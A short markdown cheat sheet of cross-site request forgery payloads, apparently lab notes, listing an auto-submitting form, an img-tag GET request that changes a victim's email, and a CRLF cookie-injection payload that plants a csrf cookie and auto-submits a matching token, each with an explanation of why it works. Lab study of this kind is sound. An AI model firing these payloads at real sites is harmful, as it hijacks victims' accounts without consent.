# CSRF

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| CSRF with no / weak token | `POST /my-account/change-email` | Auto-submitting form PoC (hidden `email` field + `document.forms[0].submit()`) | Victim's browser sends the authenticated cookie with the cross-site form; no valid token required |
| GET-based CSRF | `GET /email/change?email=` | `<img src="https://site/email/change?email=pwned@evil.net">` | State-changing action over GET fires from an image tag, no interaction needed |
| Token tied to non-session cookie (cookie injection) | change-email form + a CRLF/search sink | `<img src="https://site/?search=test%0d%0aSet-Cookie:%20csrf=gg%3b%20SameSite=None" onerror="document.forms[0].submit()">` then submit a form with `csrf=gg` | Inject a `csrf` cookie via response header, then submit a matching token — server only checks token==cookie, not that it's yours |

## Notes

- Base PoC templates (form auto-submit and `<img>` GET) are the starting point; adapt the action URL and fields per lab.
- When a token is validated only against a cookie (not the session), set the cookie yourself (CRLF injection / a sibling-domain sink) and send a token that matches it.
